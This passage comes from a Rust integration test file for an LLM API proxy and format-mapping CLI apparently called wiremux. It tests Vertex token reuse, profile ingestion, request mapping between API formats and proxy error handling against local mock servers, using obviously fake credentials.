        "must name the stream transport context, got: {resp}"
    );
}

#[test]
fn proxy_vertex_reuses_provider_and_mints_once() {
    use std::sync::Arc;
    use std::sync::atomic::AtomicU64;

    let hits = Arc::new(AtomicU64::new(0));
    let token_hits = Arc::clone(&hits);
    let token_srv = TcpListener::bind("127.0.0.1:0").expect("token bind");
    let token_addr = token_srv.local_addr().expect("addr");
    token_srv.set_nonblocking(true).expect("token nonblocking");
    let stop = Arc::new(AtomicU64::new(0));
    let stop_flag = Arc::clone(&stop);
    let token_thread = std::thread::spawn(move || {
        let deadline = Instant::now() + Duration::from_secs(8);
        while stop_flag.load(Ordering::Relaxed) == 0 && Instant::now() < deadline {
            match token_srv.accept() {
                Ok((mut stream, _)) => {
                    token_hits.fetch_add(1, Ordering::Relaxed);
                    // A nonblocking listener can hand back a nonblocking
                    // socket on Windows. A write that returns early would
                    // leave the proxy waiting on this token response.
                    stream.set_nonblocking(false).ok();
                    stream.set_read_timeout(Some(Duration::from_secs(2))).ok();
                    stream.set_write_timeout(Some(Duration::from_secs(2))).ok();
                    let mut buf = [0u8; 8192];
                    let _ = stream.read(&mut buf);
                    let body =
                        r#"{"access_token":"ya29.once","expires_in":3600,"token_type":"Bearer"}"#;
                    let resp = format!(
                        "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
                        body.len()
                    );
                    let _ = stream.write_all(resp.as_bytes());
                }
                Err(err) if err.kind() == std::io::ErrorKind::WouldBlock => {
                    std::thread::sleep(Duration::from_millis(20));
                }
                Err(_) => break,
            }
        }
    });

    let upstream = TcpListener::bind("127.0.0.1:0").expect("upstream bind");
    let upstream_addr = upstream.local_addr().expect("addr");
    upstream
        .set_nonblocking(true)
        .expect("upstream nonblocking");
    let upstream_thread = std::thread::spawn(move || {
        let mut seen = Vec::new();
        let deadline = Instant::now() + Duration::from_secs(8);
        while seen.len() < 2 && Instant::now() < deadline {
            match upstream.accept() {
                Ok((mut stream, _)) => {
                    stream.set_nonblocking(false).ok();
                    stream.set_read_timeout(Some(Duration::from_secs(2))).ok();
                    stream.set_write_timeout(Some(Duration::from_secs(2))).ok();
                    let mut buf = [0u8; 8192];
                    let n = stream.read(&mut buf).unwrap_or(0);
                    seen.push(String::from_utf8_lossy(&buf[..n]).into_owned());
                    let body = r#"{"candidates":[{"content":{"parts":[{"text":"ok"}]},"finishReason":"STOP"}]}"#;
                    let resp = format!(
                        "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
                        body.len()
                    );
                    let _ = stream.write_all(resp.as_bytes());
                }
                Err(err) if err.kind() == std::io::ErrorKind::WouldBlock => {
                    std::thread::sleep(Duration::from_millis(20));
                }
                Err(_) => break,
            }
        }
        seen
    });

    let (home, mut cmd) = isolated_home();
    let adc_path = home.path().join("adc.json");
    std::fs::write(
        &adc_path,
        format!(
            r#"{{"type":"authorized_user","client_id":"123.apps.googleusercontent.com","client_secret":"user-secret","refresh_token":"1//refresh-me","token_uri":"http://{token_addr}/token"}}"#
        ),
    )
    .expect("write adc");
    let dir = unique_scratch();
    let profile = write_profile(
        &dir,
        "vertex-mint.toml",
        &format!(
            r#"
schema_version = 1
id = "vertex-mint"
wire = "gemini"
auth_scheme = "bearer"
base_url = "http://{upstream_addr}"
chat_path = "/v1/projects/p/locations/us/publishers/google/models/{{model}}:generateContent"
gcp_key_env = "GOOGLE_APPLICATION_CREDENTIALS"
"#
        ),
    );

    let mut child = cmd
        .env("GOOGLE_APPLICATION_CREDENTIALS", &adc_path)
        .args([
            "proxy",
            "--listen",
            "127.0.0.1:0",
            "--from",
            "chat",
            "--profile",
            profile.to_str().expect("utf8"),
        ])
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .expect("spawn proxy");

    let listen = read_listen_addr(child.stdout.as_mut().expect("stdout"));
    let body = r#"{"model":"gemini-2.0-flash","stream":false,"messages":[{"role":"user","content":"hi"}]}"#;
    let req = format!(
        "POST /v1/chat/completions HTTP/1.1\r\nHost: 127.0.0.1\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
        body.len()
    );
    for _ in 0..2 {
        let mut client = TcpStream::connect(listen).expect("connect proxy");
        client
            .set_read_timeout(Some(Duration::from_secs(5)))
            .expect("timeout");
        client.write_all(req.as_bytes()).expect("write");
        let mut resp = String::new();
        let _ = client.read_to_string(&mut resp);
        assert!(
            resp.contains("HTTP/1.1 200"),
            "vertex proxy must return 200, got: {resp}"
        );
        assert!(
            resp.contains("\"object\":\"chat.completion\""),
            "vertex Gemini text must map to a chat completion, got: {resp}"
        );
        assert!(
            resp.contains("\"content\":\"ok\""),
            "vertex Gemini text must map to assistant content, got: {resp}"
        );
    }
    let _ = child.kill();
    let _ = child.wait();
    stop.store(1, Ordering::Relaxed);
    let _ = token_thread.join();
    let seen = upstream_thread.join().expect("upstream");
    assert_eq!(seen.len(), 2, "two upstream calls, got {seen:?}");
    assert_eq!(
        hits.load(Ordering::Relaxed),
        1,
        "Vertex ADC must mint once per token lifetime, not per request"
    );
}

fn http_head_and_body(resp: &[u8]) -> (String, Vec<u8>) {
    let sep = resp
        .windows(4)
        .position(|w| w == b"\r\n\r\n")
        .expect("http header terminator");
    let head = String::from_utf8_lossy(&resp[..sep]).into_owned();
    let raw = &resp[sep + 4..];
    let body = if head
        .to_ascii_lowercase()
        .contains("transfer-encoding: chunked")
    {
        decode_chunked(raw)
    } else {
        raw.to_vec()
    };
    (head, body)
}

fn decode_chunked(mut raw: &[u8]) -> Vec<u8> {
    let mut out = Vec::new();
    while !raw.is_empty() {
        let Some(nl) = raw.windows(2).position(|w| w == b"\r\n") else {
            break;
        };
        let size_line = std::str::from_utf8(&raw[..nl]).unwrap_or("");
        let size = usize::from_str_radix(size_line.trim(), 16).unwrap_or(0);
        raw = &raw[nl + 2..];
        if size == 0 {
            break;
        }
        if raw.len() < size {
            break;
        }
        out.extend_from_slice(&raw[..size]);
        raw = &raw[size..];
        if raw.starts_with(b"\r\n") {
            raw = &raw[2..];
        }
    }
    out
}

fn eventstream_raw_payloads(mut raw: &[u8]) -> Vec<serde_json::Value> {
    let mut out = Vec::new();
    while raw.len() >= 16 {
        let total = u32::from_be_bytes(raw[0..4].try_into().expect("total")) as usize;
        if total < 16 || total > raw.len() {
            break;
        }
        let headers_len = u32::from_be_bytes(raw[4..8].try_into().expect("headers")) as usize;
        let start = 12usize.saturating_add(headers_len);
        let end = total.saturating_sub(4);
        if start < end
            && end <= raw.len()
            && let Ok(value) = serde_json::from_slice(&raw[start..end])
        {
            out.push(value);
        }
        raw = &raw[total..];
    }
    out
}

fn eventstream_frames(body: &[u8]) -> Vec<wiremux::stream::RawSse> {
    let mut reader = wiremux::stream::EventStreamReader::new();
    let (mut frames, err) = reader.feed(body).expect("eventstream feed");
    assert!(err.is_none(), "{err:?}");
    if let Some(last) = reader.finish().expect("eventstream finish") {
        frames.push(last);
    }
    frames
}

fn read_listen_addr(stdout: &mut impl Read) -> std::net::SocketAddr {
    let deadline = Instant::now() + Duration::from_secs(5);
    let mut buf = Vec::new();
    let mut byte = [0u8; 1];
    while Instant::now() < deadline {
        match stdout.read(&mut byte) {
            Ok(1) => {
                buf.push(byte[0]);
                if byte[0] == b'\n' {
                    let line = String::from_utf8_lossy(&buf);
                    if let Some(addr) = line
                        .split_whitespace()
                        .rev()
                        .find_map(|tok| tok.trim().parse::<std::net::SocketAddr>().ok())
                    {
                        return addr;
                    }
                    buf.clear();
                }
            }
            Ok(0) => break,
            Ok(_) => {}
            Err(err) if err.kind() == std::io::ErrorKind::WouldBlock => {
                std::thread::sleep(Duration::from_millis(20));
            }
            Err(_) => std::thread::sleep(Duration::from_millis(20)),
        }
    }
    panic!(
        "proxy did not print a listen address; got: {}",
        String::from_utf8_lossy(&buf)
    );
}

const INGEST_FIXTURE: &str = r#"
{
  "groq": {
    "id": "groq",
    "name": "Groq",
    "env": ["GROQ_API_KEY"],
    "npm": "@ai-sdk/groq"
  },
  "deepseek": {
    "id": "deepseek",
    "name": "DeepSeek",
    "env": ["DEEPSEEK_API_KEY"],
    "npm": "@ai-sdk/openai-compatible",
    "api": "https://api.deepseek.com"
  },
  "azure": {
    "id": "azure",
    "name": "Azure",
    "env": ["AZURE_API_KEY"],
    "npm": "@ai-sdk/azure"
  }
}
"#;

#[test]
fn profile_ingest_from_file_writes_user_dir() {
    let scratch = unique_scratch();
    let catalog = scratch.join("catalog.json");
    std::fs::write(&catalog, INGEST_FIXTURE).expect("catalog");
    let dest = scratch.join("profiles");
    let (_home, mut cmd) = isolated_home();
    let out = cmd
        .args([
            "profile",
            "ingest",
            "--from-file",
            catalog.to_str().expect("utf8"),
            "--vendor",
            "groq",
            "--vendor",
            "deepseek",
            "--force",
            "--dir",
            dest.to_str().expect("utf8"),
        ])
        .output()
        .expect("run");
    assert_eq!(out.status.code(), Some(0), "{:?}", out);
    let stdout = String::from_utf8_lossy(&out.stdout);
    assert!(stdout.contains("wrote"), "{stdout}");
    let groq = std::fs::read_to_string(dest.join("groq.toml")).expect("groq");
    assert!(groq.contains("id = \"groq\""));
    assert!(groq.contains("https://api.groq.com"));
    assert!(groq.contains("/openai/v1/chat/completions"));
    let (_home, mut list) = isolated_home();
    list.env("WIREMUX_PROFILE_DIR", &dest);
    let listed = list.args(["profile", "list"]).output().expect("list");
    assert_eq!(listed.status.code(), Some(0), "{:?}", listed);
    let ids = String::from_utf8_lossy(&listed.stdout);
    assert!(ids.contains("groq"), "{ids}");
    assert!(ids.contains("deepseek"), "{ids}");
}

#[test]
fn profile_ingest_litellm_missing_shipped_id_is_not_in_catalog() {
    let scratch = unique_scratch();
    let catalog = scratch.join("litellm.json");
    std::fs::write(
        &catalog,
        r#"{
  "publicai": {
    "base_url": "https://api.publicai.co/v1",
    "api_key_env": "PUBLICAI_API_KEY"
  }
}"#,
    )
    .expect("catalog");
    let dest = scratch.join("profiles");
    let (_home, mut cmd) = isolated_home();
    let out = cmd
        .args([
            "profile",
            "ingest",
            "--source",
            "litellm",
            "--from-file",
            catalog.to_str().expect("utf8"),
            "--vendor",
            "groq",
            "--dry-run",
            "--dir",
            dest.to_str().expect("utf8"),
        ])
        .output()
        .expect("run");
    assert_eq!(out.status.code(), Some(1), "{:?}", out);
    let err = String::from_utf8_lossy(&out.stderr);
    assert!(err.contains("groq"), "{err}");
    assert!(err.contains("not in catalog"), "{err}");
    assert!(
        !err.contains("already shipped"),
        "catalog miss must win over shipped skip, got {err}"
    );
}

#[test]
fn profile_ingest_writes_azure_deployment_template() {
    let scratch = unique_scratch();
    let catalog = scratch.join("catalog.json");
    std::fs::write(
        &catalog,
        r#"{
  "azure": {
    "id": "azure",
    "name": "Azure",
    "env": ["AZURE_RESOURCE_NAME", "AZURE_API_KEY"],
    "npm": "@ai-sdk/azure"
  }
}"#,
    )
    .expect("catalog");
    let dest = scratch.join("profiles");
    let (_home, mut cmd) = isolated_home();
    let out = cmd
        .args([
            "profile",
            "ingest",
            "--from-file",
            catalog.to_str().expect("utf8"),
            "--vendor",
            "azure",
            "--dir",
            dest.to_str().expect("utf8"),
        ])
        .output()
        .expect("run");
    assert_eq!(out.status.code(), Some(0), "{:?}", out);
    let body = std::fs::read_to_string(dest.join("azure.toml")).expect("azure");
    assert!(body.contains("deployments/{model}/chat/completions"));
    assert!(body.contains("header:api-key"));
}

fn run_map(args: &[&str], stdin_body: Option<&[u8]>) -> std::process::Output {
    let (_home, mut cmd) = isolated_home();
    cmd.args(args).stdout(Stdio::piped()).stderr(Stdio::piped());
    if stdin_body.is_some() {
        cmd.stdin(Stdio::piped());
    }
    let mut child = cmd.spawn().expect("spawn map");
    if let Some(body) = stdin_body {
        child
            .stdin
            .as_mut()
            .expect("stdin")
            .write_all(body)
            .expect("write stdin");
    }
    child.wait_with_output().expect("wait map")
}

#[test]
fn map_chat_stdin_to_messages_prints_body() {
    let out = run_map(
        &["map", "--from", "chat", "--to", "messages", "-"],
        Some(br#"{"model":"gpt-4o","messages":[{"role":"user","content":"ping"}]}"#),
    );
    assert_eq!(out.status.code(), Some(0), "{out:?}");
    let stdout = String::from_utf8(out.stdout).expect("utf8");
    let parsed: serde_json::Value = serde_json::from_str(stdout.trim()).expect(&stdout);
    assert!(parsed["messages"].is_array(), "{stdout}");
    assert_eq!(parsed["max_tokens"].as_u64(), Some(4096), "{stdout}");
    assert!(stdout.contains("ping"), "{stdout}");
}

#[test]
fn map_same_wire_messages_keeps_forced_tool_on_opus_55() {
    let out = run_map(
        &["map", "--from", "messages", "--to", "messages", "-"],
        Some(
            br#"{"model":"claude-opus-5-5","max_tokens":16,"tool_choice":{"type":"tool","name":"get_weather","disable_parallel_tool_use":true},"messages":[{"role":"user","content":"hi"}]}"#,
        ),
    );
    assert_eq!(out.status.code(), Some(0), "{out:?}");
    let stdout = String::from_utf8(out.stdout).expect("utf8");
    let body: serde_json::Value = serde_json::from_str(stdout.trim()).expect(&stdout);
    assert_eq!(body["tool_choice"]["type"], "tool", "{stdout}");
    assert_eq!(body["tool_choice"]["name"], "get_weather", "{stdout}");
    assert_eq!(
        body["tool_choice"]["disable_parallel_tool_use"], true,
        "{stdout}"
    );
    let err = String::from_utf8_lossy(&out.stderr);
    assert!(
        !err.contains("model forces tool_choice auto"),
        "same-wire map must leave the forced tool, got {err}"
    );
}

#[test]
fn map_chat_forced_tool_on_opus_55_prints_auto() {
    let out = run_map(
        &["map", "--from", "chat", "--to", "messages", "-"],
        Some(
            br#"{"model":"claude-opus-5-5","max_tokens":16,"messages":[{"role":"user","content":"hi"}],"tool_choice":{"type":"function","function":{"name":"get_weather"}},"parallel_tool_calls":false}"#,
        ),
    );
    assert_eq!(out.status.code(), Some(0), "{out:?}");
    let stdout = String::from_utf8(out.stdout).expect("utf8");
    let body: serde_json::Value = serde_json::from_str(stdout.trim()).expect(&stdout);
    assert_eq!(body["tool_choice"]["type"], "auto", "{stdout}");
    assert!(body["tool_choice"].get("name").is_none(), "{stdout}");
    assert_eq!(
        body["tool_choice"]["disable_parallel_tool_use"], true,
        "{stdout}"
    );
    assert!(
        !stdout.contains("model forces tool_choice auto"),
        "{stdout}"
    );
    let err = String::from_utf8_lossy(&out.stderr);
    assert!(
        err.contains("degrade sampling.tool_choice: model forces tool_choice auto"),
        "{err}"
    );
}

#[test]
fn map_reads_a_request_file() {
    let dir = unique_scratch();
    let path = dir.join("chat.json");
    std::fs::write(
        &path,
        r#"{"model":"gpt-4o","messages":[{"role":"user","content":"ping"}]}"#,
    )
    .expect("request");
    let out = run_map(
        &[
            "map",
            "--from",
            "chat-completions",
            "--to",
            "messages",
            path.to_str().expect("utf8"),
        ],
        None,
    );
    assert_eq!(out.status.code(), Some(0), "{out:?}");
    let stdout = String::from_utf8(out.stdout).expect("utf8");
    let parsed: serde_json::Value = serde_json::from_str(stdout.trim()).expect(&stdout);
    assert!(parsed["messages"].is_array(), "{stdout}");
    assert_eq!(parsed["max_tokens"].as_u64(), Some(4096), "{stdout}");
    assert_eq!(
        parsed["messages"][0]["content"][0]["text"], "ping",
        "{stdout}"
    );
}

#[test]
fn map_gemini_without_model_omits_empty_model() {
    let dir = unique_scratch();
    let path = dir.join("gem.json");
    std::fs::write(
        &path,
        r#"{"contents":[{"role":"user","parts":[{"text":"ping"}]}]}"#,
    )
    .expect("request");
    let path = path.to_str().expect("utf8");
    for dest in ["chat", "messages", "responses"] {
        let out = run_map(&["map", "--from", "gemini", "--to", dest, path], None);
        assert_eq!(out.status.code(), Some(0), "{dest} {out:?}");
        let stdout = String::from_utf8(out.stdout).expect("utf8");
        assert!(
            !stdout.contains("\"model\":\"\""),
            "{dest} wrote an empty model: {stdout}"
        );
        let err = String::from_utf8_lossy(&out.stderr);
        assert!(
            err.contains("drop model: empty model is omitted"),
            "{dest} stderr: {err}"
        );
    }
}

#[test]
fn map_directory_says_directory() {
    let dir = unique_scratch();
    let out = run_map(
        &[
            "map",
            "--from",
            "chat",
            "--to",
            "messages",
            dir.to_str().expect("utf8"),
        ],
        None,
    );
    assert_eq!(out.status.code(), Some(1), "{out:?}");
    assert!(out.stdout.is_empty(), "{out:?}");
    let err = String::from_utf8_lossy(&out.stderr);
    assert!(
        err.contains("is a directory"),
        "a directory path must not look like a permission error, got: {err}"
    );
}

#[test]
fn map_invalid_json_exits_1_without_a_body() {
    let out = run_map(&["map", "--from", "messages", "--to", "chat"], Some(b"{"));
    assert_eq!(out.status.code(), Some(1), "{out:?}");
    assert!(out.stdout.is_empty(), "{out:?}");
    let err = String::from_utf8_lossy(&out.stderr);
    assert!(
        err.to_lowercase().contains("json") || err.contains("invalid"),
        "{err}"
    );
}

#[test]
fn map_unknown_dest_names_the_to_flag() {
    let out = run_map(&["map", "--from", "chat", "--to", "nope"], None);
    assert_eq!(out.status.code(), Some(1), "{out:?}");
    let err = String::from_utf8_lossy(&out.stderr);
    assert!(err.contains("--to"), "{err}");
    assert!(!err.contains("--from"), "{err}");
}

#[test]
fn map_unknown_source_names_the_from_flag() {
    let out = run_map(&["map", "--from", "nope", "--to", "chat"], None);
    assert_eq!(out.status.code(), Some(1), "{out:?}");
    let err = String::from_utf8_lossy(&out.stderr);
    assert!(err.contains("unknown --from `nope`"), "{err}");
    assert!(!err.contains("--to"), "{err}");
}

#[test]
fn proxy_missing_profile_does_not_hide_listen_or_timeout() {
    let (_home, mut cmd) = isolated_home();
    let listen = cmd
        .args([
            "proxy",
            "--listen",
            "127.0.0.1",
            "--from",
            "chat",
            "--profile",
            "no-such-profile-id",
        ])
        .output()
        .expect("run");
    assert_eq!(listen.status.code(), Some(1), "{listen:?}");
    let err = String::from_utf8_lossy(&listen.stderr);
    assert!(
        err.contains("127.0.0.1:<port>"),
        "missing profile must not hide the listen address, got {err}"
    );
    assert!(
        !err.contains("not found"),
        "listen error is first, got {err}"
    );

    let (_home, mut cmd) = isolated_home();
    let timeout = cmd
        .args([
            "proxy",
            "--listen",
            "127.0.0.1:9",
            "--from",
            "chat",
            "--profile",
            "no-such-profile-id",
            "--read-timeout-secs",
            "0",
        ])
        .output()
        .expect("run");
    assert_eq!(timeout.status.code(), Some(1), "{timeout:?}");
    let err = String::from_utf8_lossy(&timeout.stderr);
    assert!(
        err.contains("--read-timeout-secs must be greater than 0"),
        "{err}"
    );
    assert!(!err.contains("not found"), "{err}");

    let (_home, mut cmd) = isolated_home();
    let both = cmd
        .args([
            "proxy",
            "--listen",
            "127.0.0.1",
            "--from",
            "chat",
            "--profile",
            "no-such-profile-id",
            "--read-timeout-secs",
            "0",
        ])
        .output()
        .expect("run");
    let err = String::from_utf8_lossy(&both.stderr);
    assert!(
        err.contains("127.0.0.1:<port>"),
        "a bad listen address wins over the timeout, got {err}"
    );
    assert!(!err.contains("--read-timeout-secs"), "{err}");
}

#[test]
fn proxy_read_timeout_zero_exits_before_listen() {
    let (_home, mut cmd) = isolated_home();
    let out = cmd
        .args([
            "proxy",
            "--from",
            "chat",
            "--profile",
            "ollama",
            "--read-timeout-secs",
            "0",
        ])
        .output()
        .expect("run");
    assert_eq!(out.status.code(), Some(1), "{out:?}");
    let err = String::from_utf8_lossy(&out.stderr);
    assert!(
        err.contains("--read-timeout-secs must be greater than 0"),
        "{err}"
    );
    let stdout = String::from_utf8_lossy(&out.stdout);
    assert!(
        !stdout.contains("listening"),
        "zero timeout must not bind, got {stdout}"
    );
}

#[test]
fn proxy_logs_upstream_connect_failure() {
    let dir = unique_scratch();
    let profile = write_profile(
        &dir,
        "down.toml",
        r#"
schema_version = 1
id = "down"
wire = "chat-completions"
auth_scheme = "none"
base_url = "http://127.0.0.1:1"
chat_path = "/v1/chat/completions"
"#,
    );
    let (_home, mut cmd) = isolated_home();
    let mut child = cmd
        .args([
            "proxy",
            "--listen",
            "127.0.0.1:0",
            "--from",
            "chat",
            "--profile",
            profile.to_str().expect("utf8"),
        ])
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .expect("spawn proxy");
    let listen = read_listen_addr(child.stdout.as_mut().expect("stdout"));
    let body = br#"{"model":"gpt-4o","messages":[{"role":"user","content":"ping"}]}"#;
    let req = format!(
        "POST /v1/chat/completions HTTP/1.1\r\nHost: 127.0.0.1\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n",
        body.len()
    );
    let mut client = TcpStream::connect(listen).expect("connect proxy");
    client
        .set_read_timeout(Some(Duration::from_secs(3)))
        .expect("timeout");
    client.write_all(req.as_bytes()).expect("write headers");
    client.write_all(body).expect("write body");
    let mut resp = String::new();
    let _ = client.read_to_string(&mut resp);
    let mut err_handle = child.stderr.take().expect("stderr");
    let _ = child.kill();
    let _ = child.wait();
    let mut err = String::new();
    err_handle.read_to_string(&mut err).expect("read stderr");
    assert!(
        resp.contains("502") || resp.to_ascii_lowercase().contains("upstream"),
        "{resp}"
    );
    assert!(
        err.contains("POST /v1/chat/completions") && err.contains("upstream=error"),
        "{err}"
    );
}

#[test]
fn proxy_logs_missing_model_before_upstream() {
    let dir = unique_scratch();
    let profile = write_profile(
        &dir,
        "no-model.toml",
        r#"
schema_version = 1
id = "no-model"
wire = "converse"
auth_scheme = "none"
base_url = "http://127.0.0.1:1"
chat_path = "/model/{model}/converse"
"#,
    );
    let (_home, mut cmd) = isolated_home();
    let mut child = cmd
        .args([
            "proxy",
            "--listen",
            "127.0.0.1:0",
            "--from",
            "chat",
            "--profile",
            profile.to_str().expect("utf8"),
        ])
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .expect("spawn proxy");
    let listen = read_listen_addr(child.stdout.as_mut().expect("stdout"));
    let body = br#"{"messages":[{"role":"user","content":"ping"}]}"#;
    let req = format!(
        "POST /v1/chat/completions HTTP/1.1\r\nHost: 127.0.0.1\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n",
        body.len()
    );
    let mut client = TcpStream::connect(listen).expect("connect proxy");
    client
        .set_read_timeout(Some(Duration::from_secs(3)))
        .expect("timeout");
    client.write_all(req.as_bytes()).expect("write headers");
    client.write_all(body).expect("write body");
    let mut resp = String::new();
    let _ = client.read_to_string(&mut resp);
    let mut err_handle = child.stderr.take().expect("stderr");
    let _ = child.kill();
    let _ = child.wait();
    let mut err = String::new();
    err_handle.read_to_string(&mut err).expect("read stderr");
    assert!(resp.contains("400"), "{resp}");
    assert!(resp.contains("{model}"), "{resp}");
    assert!(
        err.contains("upstream=error") && err.contains("{model}"),
        "{err}"
    );
}

#[test]
fn proxy_logs_an_oversized_upstream_body() {
    let listener = TcpListener::bind("127.0.0.1:0").expect("bind");
    let addr = listener.local_addr().expect("addr");
    std::thread::spawn(move || {
        let Ok((mut sock, _)) = listener.accept() else {
            return;
        };
        let _ = sock.set_read_timeout(Some(Duration::from_secs(2)));
        let mut buf = [0_u8; 2048];
        let _ = sock.read(&mut buf);
        let header = b"HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: 20000000\r\nConnection: close\r\n\r\n";
        let _ = sock.write_all(header);
        let _ = sock.write_all(b"{}");
    });
    let dir = unique_scratch();
    let profile = write_profile(
        &dir,
        "huge.toml",
        &format!(
            r#"
schema_version = 1
id = "huge"
wire = "chat-completions"
auth_scheme = "none"
base_url = "http://{addr}"
chat_path = "/v1/chat/completions"
"#
        ),
    );
    let (_home, mut cmd) = isolated_home();
    let mut child = cmd
        .args([
            "proxy",
            "--listen",
            "127.0.0.1:0",
            "--from",
            "chat",
            "--profile",
            profile.to_str().expect("utf8"),
        ])
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .expect("spawn proxy");
    let listen = read_listen_addr(child.stdout.as_mut().expect("stdout"));
    let body = br#"{"model":"gpt-4o","messages":[{"role":"user","content":"ping"}]}"#;
    let req = format!(
        "POST /v1/chat/completions HTTP/1.1\r\nHost: 127.0.0.1\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n",
        body.len()
    );
    let mut client = TcpStream::connect(listen).expect("connect proxy");
    client
        .set_read_timeout(Some(Duration::from_secs(3)))
        .expect("timeout");
    client.write_all(req.as_bytes()).expect("write headers");
    client.write_all(body).expect("write body");
    let mut resp = String::new();
    let _ = client.read_to_string(&mut resp);
    let mut err_handle = child.stderr.take().expect("stderr");
    let _ = child.kill();
    let _ = child.wait();
    let mut err = String::new();
    err_handle.read_to_string(&mut err).expect("read stderr");
    assert!(resp.contains("502"), "{resp}");
    assert!(resp.contains("upstream body too large"), "{resp}");
    assert!(
        err.contains("upstream=error") && err.contains("upstream body too large"),
        "{err}"
    );
}

#[test]
fn proxy_stream_reset_sends_a_json_error_event() {
    let listener = TcpListener::bind("127.0.0.1:0").expect("bind");
    let addr = listener.local_addr().expect("addr");
    std::thread::spawn(move || {
        let Ok((mut sock, _)) = listener.accept() else {
            return;
        };
        let _ = sock.set_read_timeout(Some(Duration::from_secs(2)));
        let mut buf = [0_u8; 4096];
        let _ = sock.read(&mut buf);
        let payload = b"data: {\"choices\":[{\"delta\":{\"content\":\"hi\"}}]}\n\n";
        let header = format!(
            "HTTP/1.1 200 OK\r\nContent-Type: text/event-stream\r\nContent-Length: {}\r\nConnection: close\r\n\r\n",
            payload.len() + 64
        );
        let _ = sock.write_all(header.as_bytes());
        let _ = sock.write_all(payload);
    });
    let dir = unique_scratch();
    let profile = write_profile(
        &dir,
        "stream-reset.toml",
        &format!(
            r#"
schema_version = 1
id = "stream-reset"
wire = "chat-completions"
auth_scheme = "none"
base_url = "http://{addr}"
chat_path = "/v1/chat/completions"
"#
        ),
    );
    let (_home, mut cmd) = isolated_home();
    let mut child = cmd
        .args([
            "proxy",
            "--listen",
            "127.0.0.1:0",
            "--from",
            "chat",
            "--profile",
            profile.to_str().expect("utf8"),
        ])
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .expect("spawn proxy");
    let listen = read_listen_addr(child.stdout.as_mut().expect("stdout"));
    let body = br#"{"model":"gpt-4o","stream":true,"messages":[{"role":"user","content":"ping"}]}"#;
    let req = format!(
        "POST /v1/chat/completions HTTP/1.1\r\nHost: 127.0.0.1\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n",
        body.len()
    );
    let mut client = TcpStream::connect(listen).expect("connect proxy");
    client
        .set_read_timeout(Some(Duration::from_secs(3)))
        .expect("timeout");
    client.write_all(req.as_bytes()).expect("write headers");
    client.write_all(body).expect("write body");
    let mut resp = String::new();
    let _ = client.read_to_string(&mut resp);
    let mut err_handle = child.stderr.take().expect("stderr");
    let _ = child.kill();
    let _ = child.wait();
    let mut err = String::new();
    err_handle.read_to_string(&mut err).expect("read stderr");
    assert!(
        resp.contains("server_error"),
        "a stream reset must be a JSON error event, got: {resp}"
    );
    assert!(
        resp.contains("upstream stream"),
        "the error event must name the stream failure, got: {resp}"
    );
    assert!(
        err.contains("upstream=error") && err.contains("upstream stream"),
        "{err}"
    );
}

#[test]
fn proxy_same_wire_html_event_stream_is_an_error() {
    let listener = TcpListener::bind("127.0.0.1:0").expect("bind");
    let addr = listener.local_addr().expect("addr");
    std::thread::spawn(move || {
        let Ok((mut sock, _)) = listener.accept() else {
            return;
        };
        let _ = sock.set_read_timeout(Some(Duration::from_secs(2)));
        let mut buf = [0_u8; 4096];
        let _ = sock.read(&mut buf);
        let payload = b"<html>login</html>";
        let header = format!(
            "HTTP/1.1 200 OK\r\nContent-Type: text/event-stream\r\nContent-Length: {}\r\nConnection: close\r\n\r\n",
            payload.len()
        );
        let _ = sock.write_all(header.as_bytes());
        let _ = sock.write_all(payload);
    });
    let dir = unique_scratch();
    let profile = write_profile(
        &dir,
        "same-wire-html.toml",
        &format!(
            r#"
schema_version = 1
id = "same-wire-html"
wire = "chat-completions"
auth_scheme = "none"
base_url = "http://{addr}"
chat_path = "/v1/chat/completions"
"#
        ),
    );
    let (_home, mut cmd) = isolated_home();
    let mut child = cmd
        .args([
            "proxy",
            "--listen",
            "127.0.0.1:0",
            "--from",
            "chat",
            "--profile",
            profile.to_str().expect("utf8"),
        ])
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .expect("spawn proxy");
    let listen = read_listen_addr(child.stdout.as_mut().expect("stdout"));
    let body = br#"{"model":"gpt-4o","stream":true,"messages":[{"role":"user","content":"ping"}]}"#;
    let req = format!(
        "POST /v1/chat/completions HTTP/1.1\r\nHost: 127.0.0.1\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n",
        body.len()
    );
    let mut client = TcpStream::connect(listen).expect("connect proxy");
    client
        .set_read_timeout(Some(Duration::from_secs(3)))
        .expect("timeout");
    client.write_all(req.as_bytes()).expect("write headers");
    client.write_all(body).expect("write body");
    let mut resp = String::new();
    let _ = client.read_to_string(&mut resp);
    let mut err_handle = child.stderr.take().expect("stderr");
    let _ = child.kill();
    let _ = child.wait();
    let mut err = String::new();
    err_handle.read_to_string(&mut err).expect("read stderr");
    assert!(
        resp.contains("upstream stream ended before a terminal event"),
        "html labeled as an event stream must be an error event, got: {resp}\nlog: {err}"
    );
    assert!(
        !resp.contains("<html>"),
        "the html body must not be forwarded, got: {resp}"
    );
}

#[test]
fn proxy_eventstream_reset_sends_an_exception_frame() {
    let listener = TcpListener::bind("127.0.0.1:0").expect("bind");
    let addr = listener.local_addr().expect("addr");
    std::thread::spawn(move || {
        let Ok((mut sock, _)) = listener.accept() else {
            return;
        };
        let _ = sock.set_read_timeout(Some(Duration::from_secs(2)));
        let mut buf = [0_u8; 4096];
        let _ = sock.read(&mut buf);
        let payload = b"not-a-full-frame";
        let header = format!(
